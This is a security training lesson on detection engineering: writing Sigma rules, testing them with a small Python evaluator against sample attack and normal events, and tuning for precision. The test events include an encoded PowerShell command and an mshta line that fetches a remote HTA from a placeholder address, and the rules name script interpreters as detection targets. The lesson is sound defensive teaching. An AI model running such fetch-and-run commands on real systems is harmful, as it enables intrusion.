---
title: Detection engineering
module: 2
position: 2
minutes: 30
objectives:
  - Write detections in Sigma
  - Test detections against attack data
  - Measure and reduce false positives
skills: [security-monitoring-detection]
sources:
  - title: "Sigma specification"
    url: https://sigmahq.io/docs/basics/rules.html
  - title: "SigmaHQ rule repository"
    url: https://github.com/SigmaHQ/sigma
  - title: "Atomic Red Team"
    url: https://github.com/redcanaryco/atomic-red-team
---

## Why this matters

Detections are the SOC's product. A good detection catches real attacks with few false alarms, is understood by every analyst, and keeps working when tools change. **Detection engineering** treats detections like software: written in a standard format, version-controlled, tested and reviewed.

## Sigma: detections as portable YAML

**Sigma** is an open, vendor-neutral format for log detections. A rule describes what to match; converters (pySigma, sigma-cli) translate it into SPL, KQL, ES|QL and other query languages. The public SigmaHQ repository has thousands of community rules.

```text
title: Office application spawns a script interpreter
id: 5a3c1d2e-0000-4000-8000-000000000001
status: experimental
description: Detects Word, Excel or Outlook starting PowerShell, cmd or wscript, typical of malicious macros.
references: [https://attack.mitre.org/techniques/T1566/001/]
tags: [attack.initial-access, attack.t1566.001, attack.execution, attack.t1059.001]
logsource: {product: windows, category: process_creation}
detection:
  parent:
    ParentImage|endswith: ['\WINWORD.EXE', '\EXCEL.EXE', '\OUTLOOK.EXE']
  child:
    Image|endswith: ['\powershell.exe', '\cmd.exe', '\wscript.exe', '\mshta.exe']
  condition: parent and child
falsepositives: [Legitimate add-ins that launch scripts; document exactly which]
level: high
```

The `detection` section holds named **selections** with field modifiers (`endswith`, `contains`, `startswith`, `re`, `all`); the `condition` combines them with `and`, `or`, `not` and `1 of`.

## Testing a rule

Detections must be tested against both **attack data** (does it fire?) and **normal data** (does it stay quiet?). Sources of attack data: **Atomic Red Team** tests, your own red team, public datasets (Mordor / Security Datasets), and real past incidents.

```python
import yaml

rule = yaml.safe_load(r"""
detection:
  parent:
    ParentImage|endswith: ['\WINWORD.EXE', '\EXCEL.EXE', '\OUTLOOK.EXE']
  child:
    Image|endswith: ['\powershell.exe', '\cmd.exe', '\wscript.exe', '\mshta.exe']
  filter_addin:
    CommandLine|contains: 'C:\Program Files\ApprovedAddin\'
  condition: parent and child and not filter_addin
""")["detection"]

def field_match(event, key, values):
    field, _, modifier = key.partition("|")
    v = str(event.get(field, "")).lower()
    values = values if isinstance(values, list) else [values]
    test = {"endswith": str.endswith, "contains": str.__contains__, "startswith": str.startswith}.get(modifier, str.__eq__)
    return any(test(v, str(x).lower()) for x in values)

def selection(event, name):
    return all(field_match(event, k, vals) for k, vals in rule[name].items())

def matches(event):        # tiny evaluator for this rule's condition only
    return selection(event, "parent") and selection(event, "child") and not selection(event, "filter_addin")

events = [
    ("macro attack", {"ParentImage": r"C:\Program Files\Microsoft Office\WINWORD.EXE", "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell -enc SQBFAFgA..."}),
    ("normal Word", {"ParentImage": r"C:\Windows\explorer.exe", "Image": r"C:\Program Files\Microsoft Office\WINWORD.EXE", "CommandLine": "WINWORD.EXE report.docx"}),
    ("approved add-in", {"ParentImage": r"C:\Program Files\Microsoft Office\EXCEL.EXE", "Image": r"C:\Windows\System32\cmd.exe", "CommandLine": r"cmd /c C:\Program Files\ApprovedAddin\sync.bat"}),
    ("Outlook to mshta", {"ParentImage": r"C:\Program Files\Microsoft Office\OUTLOOK.EXE", "Image": r"C:\Windows\System32\mshta.exe", "CommandLine": "mshta http://203.0.113.9/a.hta"}),
]
for name, e in events:
    print(f"{name:16} -> {'ALERT' if matches(e) else 'no alert'}")
```

```text
macro attack     -> ALERT
normal Word      -> no alert
approved add-in  -> no alert
Outlook to mshta -> ALERT
```

In practice, use **pySigma** or **sigma-cli** to convert and validate rules, and run tests in CI: every rule gets a "should fire" and a "should not fire" sample.

## The detection lifecycle

1. **Idea**: from threat intelligence, an incident, a hunt or an ATT&CK gap.
2. **Research**: how does the technique look in your logs? Do you have the data source?
3. **Write** the rule, mapped to ATT&CK, with severity and a triage guide.
4. **Test** with attack and normal data.
5. **Deploy** first in a **monitoring** (silent) mode, then alerting.
6. **Tune**: add precise exclusions, never broad ones.
7. **Review** regularly: is it still firing correctly? Is the data source still there?

## Precision and noise

**Precision** = true positives ÷ all alerts. A rule that fires 500 times a day with one real hit wastes hours and trains analysts to ignore it. Tune by:

- Narrowing conditions to the malicious behaviour (parent–child pairs, command-line features).
- Excluding **specific** known-good activity (exact path and signer), not whole hosts or users.
- Combining weak signals: correlation or risk-based alerting (each signal adds a risk score to the user or host; alert when the total is high).
- Adjusting severity: low-confidence detections can feed hunts instead of the queue.

## Common mistakes

- **Untested rules** that never fire, or fire on everything.
- **Broad exclusions** ("exclude all of IT's laptops") that attackers can use.
- **No documentation** for analysts on what to do.
- **Detections tied to one tool's syntax** with no source control.
- **Detecting on attacker-controlled values** such as renamed binary names only (use hashes, original file names or behaviour).

## Try it

Write the `detection` section of a Sigma rule for scheduled task creation (`schtasks.exe`) with `/create` whose command runs from a user's `AppData` folder.

Possible answer:

```text
detection:
  selection:
    Image|endswith: '\schtasks.exe'
    CommandLine|contains|all: ['/create', '\AppData\']
  condition: selection
```

## Summary

- Sigma expresses log detections in portable YAML, converted to each SIEM's language.
- Test rules against attack and normal data, deploy in monitoring mode first, and tune with precise exclusions.
- Treat detections as code: version control, ATT&CK mapping, documentation and regular review.

## Key terms

- **Detection engineering:** Designing, testing and maintaining detections.
- **Sigma:** A generic signature format for log events.
- **True / false positive:** An alert on real malicious / benign activity.
- **Precision:** The share of alerts that are true positives.
- **Risk-based alerting:** Alerting on accumulated risk scores rather than single events.
- **Atomic Red Team:** A library of small tests simulating ATT&CK techniques.
